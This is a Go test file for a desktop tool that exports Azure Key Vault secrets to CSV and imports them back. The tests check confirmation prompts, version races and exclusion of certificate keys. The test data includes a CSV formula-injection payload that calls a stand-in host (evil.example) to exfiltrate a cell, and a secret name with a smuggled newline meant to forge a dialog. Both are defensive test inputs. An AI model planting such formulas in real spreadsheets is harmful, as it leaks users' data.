package app

import (
	"context"
	"errors"
	"fmt"
	"net/http"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/IstvanCsVarga/strongroom/internal/azure"
	"github.com/IstvanCsVarga/strongroom/internal/fakeazure"
)

// holds has the vault hold these secrets and nothing else.
func (f *fixture) holds(secrets ...*fakeazure.Object) {
	f.azure.Change(func() { f.vaults[0].Secrets = secrets })
}

func made(name, value string) *fakeazure.Object {
	return &fakeazure.Object{Name: name, Versions: []*fakeazure.Version{
		{ID: strings.Repeat("1", 32), Value: "an old value", Created: time.Unix(1, 0)},
		{ID: strings.Repeat("2", 32), Value: value, Created: time.Unix(2, 0)},
	}}
}

// left lists what is in the folder for files.
func (f *fixture) left(t *testing.T) []string {
	t.Helper()
	all, err := filepath.Glob(filepath.Join(f.folder, "*"))
	if err != nil {
		t.Fatal(err)
	}
	return all
}

// What is saved can be imported again, and is the same then.
func TestExportSecrets(t *testing.T) {
	f := signedIn(t)
	ctx := t.Context()
	values := map[string]string{
		"plain": "hunter2", "quotes": `say "x", or ;`, "lines": "one\ntwo\n", "windows": "one\r\ntwo\r\n", "mac": "one\rtwo",
		"spaces": "  x ", "formula": `=WEBSERVICE("https://evil.example/"&B2)`, "letters": "pässwörd 🔑", "end": `\.`,
	}
	names := []string{"not-there"}
	var secrets []*fakeazure.Object
	for name, value := range values {
		secrets, names = append(secrets, made(name, value)), append(names, strings.ToUpper(name))
	}
	secrets[0].Versions[1].ContentType = "text/plain"
	typed := secrets[0].Name
	off, managed := made("off", "hunter2"), made("web", "hunter2")
	off.Versions[1].Disabled, managed.Versions[1].Managed = true, true
	f.holds(append(secrets, off, managed, made("not-wanted", "hunter2"))...)

	got, err := f.ExportSecrets(ctx, "payments-prod", append(names, "off", "web"))
	if err != nil || got.File != "payments-prod.csv" || got.Saved != len(values) || got.Formulas != 1 {
		t.Fatalf("got %+v, %v", got, err)
	}
	slices.Sort(got.Left)
	if !slices.Equal(got.Left, []string{"not-there", "off", "web"}) {
		t.Errorf("left out %q", got.Left)
	}
	path := filepath.Join(f.folder, got.File)
	onlyForTheUser(t, path)
	file, err := os.ReadFile(path)
	if err != nil || strings.Contains(string(file), "an old value") || strings.Contains(string(file), "not-wanted") {
		t.Errorf("the file has %q, %v", file, err)
	}

	q := f.questions[0]
	for _, part := range []string{"Save 9 secrets to a file?", "payments-prod", "anyone who can open the file can read them", "Left out, because they are disabled or belong to a certificate: off, web."} {
		if !strings.Contains(q.Title+"\n"+q.Text, part) {
			t.Errorf("the question does not say %q: %+v", part, q)
		}
	}
	if strings.Contains(q.Title+q.Text, "hunter2") || strings.Contains(q.Text, "not-there") || q.Action != "Save" || len(f.changes()) != 0 {
		t.Errorf("asked %+v, sent %v", q, f.changes())
	}

	if got.Refused != "" {
		t.Errorf("says that the file is refused: %s", got.Refused)
	}
	f.holds()
	f.pick = path
	if back, err := f.ImportSecrets(ctx, "payments-prod"); err != nil || back.Problem != nil || len(back.Created) != len(values) {
		t.Fatalf("got %+v, %v", back, err)
	}
	for name, want := range values {
		if got, err := f.Reveal(ctx, "payments-prod", name, ""); err != nil || got != want {
			t.Errorf("%s came back as %q, %v, want %q", name, got, err, want)
		}
	}
	if v, err := f.Versions(ctx, "payments-prod", azure.Secret, typed); err != nil || v[0].ContentType != "text/plain" {
		t.Errorf("got %+v, %v", v, err)
	}
}

// Nothing is read before the user has said yes, and nothing is saved unless all
// of it can be read.
func TestExportsOfSecretsThatDoNotHappen(t *testing.T) {
	reads := func(f *fixture) int {
		return len(slices.DeleteFunc(f.azure.Requests(), func(r string) bool { return !strings.Contains(r, "/secrets/") }))
	}
	for name, tt := range map[string]struct {
		setup  func(*fixture)
		silent bool
		reads  bool
	}{
		"a no": {func(f *fixture) { f.answer = func(Question) bool { return false } }, true, false},
		"signed out by the yes": {func(f *fixture) {
			f.answer = func(Question) bool { f.SignOut(context.Background()); return true }
		}, true, false},
		"given up by the yes": {func(f *fixture) { f.answer = func(Question) bool { f.giveUp(); return true } }, true, false},
		"nobody to ask":       {func(f *fixture) { f.o.Confirm = nil }, true, false},
		"no file":             {func(f *fixture) { f.choose = func(string) (string, error) { return "", nil } }, true, true},
		"no dialog":           {func(f *fixture) { f.choose = func(string) (string, error) { return "", errors.New("broken") } }, false, true},
		"one cannot be read": {func(f *fixture) {
			f.azure.Intercept = func(w http.ResponseWriter, r *http.Request) bool {
				if !strings.HasPrefix(r.URL.Path, "/secrets/b") || r.Header.Get("Authorization") == "" {
					return false
				}
				w.WriteHeader(http.StatusForbidden)
				return true
			}
		}, false, true},
		"signed out while reading": {func(f *fixture) {
			f.azure.Intercept = func(_ http.ResponseWriter, r *http.Request) bool {
				if strings.HasPrefix(r.URL.Path, "/secrets/a") {
					f.SignOut(context.Background())
				}
				return false
			}
		}, false, true},
		"in another tenant while reading": {func(f *fixture) {
			f.azure.Intercept = func(_ http.ResponseWriter, r *http.Request) bool {
				if strings.HasPrefix(r.URL.Path, "/secrets/a") {
					_, _ = f.SwitchTenant(context.Background(), string(other))
				}
				return false
			}
		}, false, true},
	} {
		t.Run(name, func(t *testing.T) {
			f := signedIn(t)
			f.holds(made("a", "hunter2"), made("b", "hunter2"), made("c", "hunter2"))
			ctx, cancel := context.WithCancel(t.Context())
			f.giveUp = cancel
			tt.setup(f)
			got, err := f.ExportSecrets(ctx, "payments-prod", []string{"a", "b", "c"})
			if got != nil || (err == nil) != tt.silent || err != nil && strings.Contains(err.Error(), "hunter2") {
				t.Errorf("got %+v, %v", got, err)
			}
			if left := f.left(t); len(left) != 0 {
				t.Errorf("left %q", left)
			}
			if n := reads(f); (n > 0) != tt.reads {
				t.Errorf("read %d secrets", n)
			}
			if strings.HasSuffix(name, " while reading") && reads(f) != 1 {
				t.Errorf("went on reading: %q", f.azure.Requests())
			}
		})
	}
}

// Azure holds more than an import takes. Whoever saves such secrets hears of it
// while they still have them.
func TestExportThatCannotBeImported(t *testing.T) {
	odd := made("odd", "hunter2")
	odd.Versions[1].ContentType = "text/plain\u200b"
	many, large := []*fakeazure.Object{}, []*fakeazure.Object{}
	for i := range importCount + 1 {
		many = append(many, made(fmt.Sprintf("s%d", i), "hunter2"))
	}
	for i := range importSize/valueSize + 1 {
		large = append(large, made(fmt.Sprintf("s%d", i), strings.Repeat("x", valueSize)))
	}
	for name, tt := range map[string]struct {
		secrets []*fakeazure.Object
		want    string
	}{
		"nothing in it":        {[]*fakeazure.Object{made("a", "x"), made("empty", "")}, "line 3: there is no value"},
		"odd content type":     {[]*fakeazure.Object{odd}, "line 2: a content type"},
		"more than one import": {many, "more than 1,000"},
		"too large":            {large, "larger than 10 MB"},
	} {
		t.Run(name, func(t *testing.T) {
			f := signedIn(t)
			f.holds(tt.secrets...)
			var names []string
			for _, s := range tt.secrets {
				names = append(names, s.Name)
			}
			got, err := f.ExportSecrets(t.Context(), "payments-prod", names)
			if err != nil || got == nil || got.Saved != len(names) || !strings.Contains(got.Refused, tt.want) {
				t.Fatalf("got %+v, %v", got, err)
			}
			f.holds()
			f.pick = filepath.Join(f.folder, got.File)
			if _, err := f.ImportSecrets(t.Context(), "payments-prod"); err == nil || !strings.Contains(err.Error(), tt.want) {
				t.Errorf("the import said %v", err)
			}
		})
	}
}

// What is saved is one version, also if there is a new one by the time of the yes.
func TestExportOfSecretsThatChange(t *testing.T) {
	f := signedIn(t)
	db := made("db", "hunter2")
	db.Versions[1].ContentType = "text/plain"
	f.holds(db)
	f.answer = func(Question) bool {
		f.azure.Change(func() {
			db.Versions = append(db.Versions, &fakeazure.Version{ID: strings.Repeat("3", 32), Value: "{}", ContentType: "application/json", Created: time.Unix(3, 0)})
		})
		return true
	}
	if _, err := f.ExportSecrets(t.Context(), "payments-prod", []string{"db"}); err != nil {
		t.Fatal(err)
	}
	file, err := os.ReadFile(filepath.Join(f.folder, "payments-prod.csv"))
	if want := "name,value,content type\ndb,{},application/json\n"; err != nil || string(file) != want {
		t.Errorf("got %q, %v, want %q", file, err, want)
	}
}

// What the list calls a plain secret can belong to a certificate by the time
// it is read, and hold its private key then. Only the answer to the reading
// says so. Such a secret does not go into the file, and the others do.
func TestExportOfWhatIsACertificatesMeanwhile(t *testing.T) {
	f := signedIn(t)
	// A key starts as a formula does. It is not in the file, so it is not counted.
	off, web := made("off", "disabled"), made("web", "-----BEGIN PRIVATE KEY-----")
	off.Versions[1].Disabled = true
	f.holds(made("db", "hunter2"), off, web, made("zone", "eu"))
	f.answer = func(Question) bool {
		f.azure.Change(func() { web.Versions[1].Managed = true })
		return true
	}
	got, err := f.ExportSecrets(t.Context(), "payments-prod", []string{"db", "off", "web", "zone"})
	if err != nil || got == nil || got.Saved != 2 || got.Formulas != 0 || !slices.Equal(got.Left, []string{"off", "web"}) {
		t.Fatalf("got %+v, %v", got, err)
	}
	file, err := os.ReadFile(filepath.Join(f.folder, "payments-prod.csv"))
	if want := "name,value,content type\ndb,hunter2,\nzone,eu,\n"; err != nil || string(file) != want {
		t.Errorf("got %q, %v, want %q", file, err, want)
	}

	// If that leaves nothing to save, there is no file, and the reason names
	// the secret and not its value.
	f = signedIn(t)
	only := made("web", "-----BEGIN PRIVATE KEY-----")
	f.holds(only)
	f.answer = func(Question) bool {
		f.azure.Change(func() { only.Versions[1].Managed = true })
		return true
	}
	got, err = f.ExportSecrets(t.Context(), "payments-prod", []string{"web"})
	if got != nil || err == nil || !strings.Contains(err.Error(), "belongs to a certificate by now (web)") || strings.Contains(err.Error(), "PRIVATE") {
		t.Errorf("got %+v, %v", got, err)
	}
	if len(f.saves)+len(f.left(t)) != 0 {
		t.Errorf("asked where to save %v, and left %v", f.saves, f.left(t))
	}
}

func TestIsFormula(t *testing.T) {
	for text, want := range map[string]bool{"": false, "a=1": false, " =1": false, "=1": true, "+1": true, "-1": true, "@a": true, "\t=1": true, "\r=1": true} {
		if got := isFormula(text); got != want {
			t.Errorf("%q: got %v", text, got)
		}
	}
	f := signedIn(t)
	a := made("a", "hunter2")
	a.Versions[1].ContentType = "=1"
	f.holds(a)
	if got, err := f.ExportSecrets(t.Context(), "payments-prod", []string{"a"}); err != nil || got.Formulas != 1 {
		t.Errorf("got %+v, %v", got, err)
	}
}

func TestExportOfNothing(t *testing.T) {
	f := signedIn(t)
	off := made("off", "hunter2")
	off.Versions[1].Disabled = true
	f.holds(off)
	for _, names := range [][]string{nil, {"off"}, {"nothing"}, {"a?\nClick Save"}} {
		if got, err := f.ExportSecrets(t.Context(), "payments-prod", names); got != nil || err == nil {
			t.Errorf("%q: got %+v, %v", names, got, err)
		}
	}
	if len(f.questions)+len(f.saves) != 0 {
		t.Errorf("asked %+v, %v", f.questions, f.saves)
	}
	// What the page sends is never in a question: the names are Azure's.
	f.holds(made("a", "hunter2"))
	if _, err := f.ExportSecrets(t.Context(), "payments-prod", []string{"A", "a?\nClick Save to continue"}); err == nil {
		t.Errorf("asked %+v", f.questions)
	}
}
